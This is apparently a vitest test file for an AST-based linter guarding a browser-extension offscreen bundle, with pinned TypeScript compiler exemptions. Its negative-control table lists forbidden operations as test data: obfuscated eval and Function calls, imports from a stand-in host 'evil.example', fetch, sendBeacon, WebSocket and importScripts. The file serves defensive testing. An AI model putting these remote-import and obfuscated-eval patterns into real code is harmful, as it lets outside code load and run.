import { createHash } from "node:crypto";
import fs from "node:fs";
import { createRequire } from "node:module";
import { describe, expect, it } from "vitest";
import {
  analyzeOffscreenBundle,
  type CompilerIdentity,
  EXPECTED_EXEMPTIONS,
  lintOffscreenBundle,
  observeInstalledTypescript,
  TYPESCRIPT_PIN,
} from "../../scripts/offscreenAstLint.ts";
import { lintOffscreenDocument } from "./manifest-lint.ts";

// Fragments copied from the real minified production chunk of typescript 5.9.3 (chunks/offscreen-*.js, 3986456 B,
// sha256 10c63fba...cb3); only the surrounding code is shortened.
const NODE_SET = "db=new Set([`node:sea`,`node:sqlite`,`node:test`,`node:test/reporters`]),fb=1;";
const NODE_BARE_PREFIX = "function mn2(e,t){return mn(e,`node:`)&&!mn(t,`node:`)?1:0}"; // bare `node:` is not a module name
// biome-ignore lint/suspicious/noTemplateCurlyInString: the fragment is compiler text that contains a literal `${`
const IMPORT_TEMPLATE = "function She(e,t){let n=SH(t);return`import(${n}${e}${n}).`}";
// biome-ignore lint/suspicious/noTemplateCurlyInString: the fragment is compiler text that contains a literal `${`
const IMPORT_TEMPLATE_2 = 'x=(a,i)=>`import("${i}").${a}`;';
const EVAL_1 = "function Yt(e){return Y(e)&&(e.escapedText===`eval`||e.escapedText===`arguments`)}";
const EVAL_2 = "function f(e){return(f2(e.right)||Y(e.right)&&e.right.escapedText===`eval`)}";
const FUNCTION_DATA =
  "e[e.Function=16]=`Function`;wr=Gy(`Function`,0,!0);t.createIdentifier(`Function`);let s=Function.prototype.toString.call(e);switch(k){case`Function`:return 1}";
const MARKERS = `var a={createLanguageService:1,SyntaxKind:2};var v=\`${TYPESCRIPT_PIN.version}\`;`;
const PIN: CompilerIdentity = { version: TYPESCRIPT_PIN.version, librarySha256: TYPESCRIPT_PIN.librarySha256 };
const compiler = (extra = "", parts: readonly string[] = [NODE_SET, EVAL_1, EVAL_2]): string =>
  [MARKERS, ...parts, IMPORT_TEMPLATE, IMPORT_TEMPLATE_2, NODE_BARE_PREFIX, FUNCTION_DATA, extra].join("\n");
const lint = (src: string, id: CompilerIdentity | undefined = PIN): string[] => lintOffscreenBundle(src, id);
const fails = (src: string, id?: CompilerIdentity): void => {
  expect(lintOffscreenBundle(src, id).length).toBeGreaterThan(0);
};

describe("positive: the reviewed compiler fragments", () => {
  it("passes the real fragments in a marked chunk when the installed compiler matches the pin", () => {
    expect(lint(compiler())).toEqual([]);
  });

  it("reports the exemption counts as evidence", () => {
    expect(analyzeOffscreenBundle(compiler(), PIN).evidence).toEqual([
      'exempt inert shape "node-core-extras": 1 (expected 1)',
      'exempt inert shape "escapedText-eval": 2 (expected 2)',
    ]);
  });

  it("does not treat `import(` text inside a template literal as an import call (it is data, no exemption needed)", () => {
    expect(lintOffscreenBundle([IMPORT_TEMPLATE, IMPORT_TEMPLATE_2].join("\n"))).toEqual([]);
  });

  it("does not flag `Function` as an enum member, a name literal or Function.prototype", () => {
    expect(lintOffscreenBundle(FUNCTION_DATA)).toEqual([]);
  });

  it("does not treat the bare prefix `node:` as a module name", () => {
    expect(lintOffscreenBundle(NODE_BARE_PREFIX)).toEqual([]);
  });
});

describe("negative controls: prohibited operations still fail, with and without the compiler context", () => {
  const prohibited: [string, string][] = [
    ["eval call", "eval(x)"],
    ["indirect eval", "(0,eval)(x)"],
    ["self.eval", "self.eval(x)"],
    ["bracket eval", 'self["eval"]("1")'],
    ["concatenated eval", 'self["ev"+"al"]("1")'],
    ["new Function", "new Function('a')"],
    ["Function call", "Function('return 1')()"],
    ["global Function call", "globalThis.Function('return 1')()"],
    ["new member Function", "new globalThis.Function('a')"],
    ["bracket Function", 'globalThis["Function"]("a")'],
    ["Function alias", "var F=Function;F('a')"],
    ["node: require", 'require("node:fs")'],
    ["node: literal alone", 'x=["node:fs"]'],
    ["node: concatenation", 'x="node"+":fs"'],
    ["dynamic import non-literal", "import(x)"],
    ["dynamic import remote", 'import("https://evil.example/a.js")'],
    ["dynamic import protocol-relative", 'import("//evil.example/a.js")'],
    ["dynamic import bare", 'import("lodash")'],
    ["dynamic import node:", "import(`node:fs`)"],
    ["dynamic import with options", 'import("./a.js",{with:{}})'],
    ["static import remote", 'import x from "https://evil.example/a.js";'],
    ["static import bare", 'import x from "lodash";'],
    ["static re-export bare", 'export * from "lodash";'],
    ["fetch", "fetch(u)"],
    ["property fetch", "self.fetch(u)"],
    ["bracket fetch", 'self["fetch"](u)'],
    ["concatenated fetch", 'self["fe"+"tch"](u)'],
    ["XMLHttpRequest", "new XMLHttpRequest()"],
    ["WebSocket", "new WebSocket(u)"],
    ["EventSource", "new EventSource(u)"],
    ["sendBeacon", "navigator.sendBeacon(u)"],
    ["SharedWorker", "new SharedWorker(u)"],
    ["Worker", "new Worker(u)"],
    ["member Worker", "new self.Worker(u)"],
    ["importScripts", "importScripts(u)"],
    ["importScripts literal", "importScripts('a.js')"],
    ["WebAssembly", "WebAssembly.instantiate(b)"],
    ["tooling path", 'var p="tools/bench/run.ts";'],
  ];

  it.each(prohibited)("fails %s in a plain chunk", (_n, code) => {
    fails(code);
  });

  it.each(prohibited)("fails %s appended to a real-compiler chunk with the pin matching", (_n, code) => {
    fails(compiler(code), PIN);
  });

  it("fails closed on a chunk that does not parse", () => {
    expect(lintOffscreenBundle("function(")[0]).toContain("cannot be verified");
  });

  it("fails (does not crash or pass) on very deep left-nested expressions", () => {
    const deep = `x=${"a+".repeat(20000)}"eval";`;
    expect(lintOffscreenBundle(deep).length).toBeGreaterThan(0);
  }, 30_000);
});

describe("mutation: any change to an exempted fragment fails", () => {
  const text = (errors: string[]): string => errors.join("\n");

  it.each([
    ["call on the literal", "e.escapedText===`eval`(1)"],
    ["loose equality", "e.escapedText==`eval`"],
    ["inequality", "e.escapedText!==`eval`"],
    ["different property", "e.text===`eval`"],
    ["literal on the left", "`eval`===e.escapedText"],
    ["call in the access chain", "f().escapedText===`eval`"],
    ["computed property", "e[`escapedText`]===`eval`"],
    ["literal as a bracket key", "self[`eval`]"],
    ["literal as call argument", "g(`eval`)"],
    ["assignment instead of comparison", "e.escapedText=`eval`"],
  ])("rejects an eval literal with changed context: %s", (_n, code) => {
    expect(text(lint(compiler(`var z=${code};`)))).toMatch(/eval/);
    // Same count as the reviewed compiler (2): the mutated shape REPLACES the second comparison, so only its context can fail it.
    const replaced = compiler("", [NODE_SET, EVAL_1, `function f(e){return(${code})}`]);
    expect(text(lint(replaced))).toMatch(/"eval"|reference to eval/);
  });

  it("rejects a real eval call next to the exempt comparisons", () => {
    expect(text(lint(compiler("eval(1);")))).toContain("reference to eval");
  });

  it("rejects a third escapedText eval comparison (count 3, expected 2)", () => {
    expect(text(lint(compiler("var z=e.escapedText===`eval`;")))).toContain(
      'typescript exemption "escapedText-eval": found 3, expected 2',
    );
  });

  it("rejects a missing escapedText eval comparison (count 1, expected 2)", () => {
    const src = compiler("", [NODE_SET, EVAL_1]);
    expect(text(lint(src))).toContain('typescript exemption "escapedText-eval": found 1, expected 2');
  });

  it.each([
    ["one extra module", "db=new Set([`node:sea`,`node:sqlite`,`node:test`,`node:test/reporters`,`node:fs`])"],
    ["one module fewer", "db=new Set([`node:sea`,`node:sqlite`,`node:test`])"],
    ["a module replaced", "db=new Set([`node:sea`,`node:sqlite`,`node:test`,`node:fs`])"],
    ["modules reordered", "db=new Set([`node:sqlite`,`node:sea`,`node:test`,`node:test/reporters`])"],
    ["a Map instead of a Set", "db=new Map([`node:sea`,`node:sqlite`,`node:test`,`node:test/reporters`])"],
    ["a plain array", "db=[`node:sea`,`node:sqlite`,`node:test`,`node:test/reporters`]"],
    ["an extra constructor argument", "db=new Set([`node:sea`,`node:sqlite`,`node:test`,`node:test/reporters`],x)"],
    ["a call on the array", "db=g([`node:sea`,`node:sqlite`,`node:test`,`node:test/reporters`])"],
    ["an element that is not a literal", "db=new Set([`node:sea`,`node:sqlite`,`node:test`,x])"],
    ["a spread element", "db=new Set([`node:sea`,`node:sqlite`,`node:test`,...x])"],
  ])("rejects a changed node: list (%s)", (_n, list) => {
    expect(lint(compiler("", [`${list},fb=1;`, EVAL_1, EVAL_2])).length).toBeGreaterThan(0);
  });

  it("rejects the node: list twice (count 2, expected 1)", () => {
    const again = "dc=new Set([`node:sea`,`node:sqlite`,`node:test`,`node:test/reporters`]);";
    expect(text(lint(compiler("", [NODE_SET, again, EVAL_1, EVAL_2])))).toContain(
      'typescript exemption "node-core-extras": found 2, expected 1',
    );
  });

  it("rejects a node: module used as a call argument next to the real list", () => {
    expect(text(lint(compiler("g(`node:sea`);")))).toContain('node: module name "node:sea"');
  });

  it("rejects a missing node: list (count 0, expected 1)", () => {
    expect(text(lint(compiler("", [EVAL_1, EVAL_2])))).toContain(
      'typescript exemption "node-core-extras": found 0, expected 1',
    );
  });

  it("rejects a compiler chunk where nothing expected is present", () => {
    expect(text(lint(MARKERS))).toContain("found 0, expected");
  });

  it("keeps a tripwire on the expected counts", () => {
    expect(EXPECTED_EXEMPTIONS).toEqual({ "node-core-extras": 1, "escapedText-eval": 2 });
  });
});

describe("mutation: identity of the compiler", () => {
  it("applies no exemption without an observed identity", () => {
    fails(compiler());
  });

  it("rejects a different installed typescript version", () => {
    const out = lint(compiler(), { ...PIN, version: "5.9.4" }).join("\n");
    expect(out).toContain("does not match the pin");
    expect(out).toContain("eval");
  });

  it("rejects an installed typescript with different library bytes (sha256)", () => {
    expect(lint(compiler(), { ...PIN, librarySha256: "0".repeat(64) }).join("\n")).toContain("does not match the pin");
  });

  it("applies no exemption to the same fragments in a chunk that is not the compiler (a marker missing)", () => {
    for (const drop of ["createLanguageService", "SyntaxKind", TYPESCRIPT_PIN.version]) {
      expect(lint(compiler().replace(drop, "zzz")).length).toBeGreaterThan(0);
    }
  });

  it("applies no exemption when the chunk carries another compiler version string", () => {
    expect(lint(compiler().replace(`\`${TYPESCRIPT_PIN.version}\``, "`5.9.4`")).length).toBeGreaterThan(0);
  });

  it("applies no exemption to app code that merely contains the fragments", () => {
    expect(lint([NODE_SET, EVAL_1, EVAL_2].join("\n")).length).toBeGreaterThan(0);
  });
});

describe("integration with the offscreen document lint", () => {
  const html = '<html><head><script type="module" src="/chunks/o.js"></script></head><body></body></html>';

  it("uses the supplied bundle lint instead of the regex lint", () => {
    expect(
      lintOffscreenDocument(
        html,
        () => compiler(),
        (s) => lintOffscreenBundle(s, PIN),
      ),
    ).toEqual([]);
  });

  it("keeps the strict regex lint by default, where the compiler fragments fail", () => {
    expect(lintOffscreenDocument(html, () => compiler()).length).toBeGreaterThan(0);
  });

  it("prefixes AST findings with the script path", () => {
    const errors = lintOffscreenDocument(
      html,
      () => "fetch(u)",
      (s) => lintOffscreenBundle(s),
    );
    expect(errors[0]).toMatch(/^\/chunks\/o\.js: offscreen bundle: reference to fetch/);
  });
});

describe("the pin matches the installed package", () => {
  it("observes exactly the pinned version and library sha256", () => {
    expect(observeInstalledTypescript(import.meta.url)).toEqual(PIN);
  });

  it("is the version declared in package.json", () => {
    const pkg = JSON.parse(fs.readFileSync(new URL("../../package.json", import.meta.url), "utf8")) as {
      dependencies: Record<string, string>;
    };
    expect(pkg.dependencies["typescript"]).toBe(TYPESCRIPT_PIN.version);
  });

  it("hashes the file that `typescript` resolves to", () => {
    const lib = createRequire(import.meta.url).resolve("typescript");
    expect(
      createHash("sha256")
        .update(new Uint8Array(fs.readFileSync(lib)))
        .digest("hex"),
    ).toBe(TYPESCRIPT_PIN.librarySha256);
  });
});
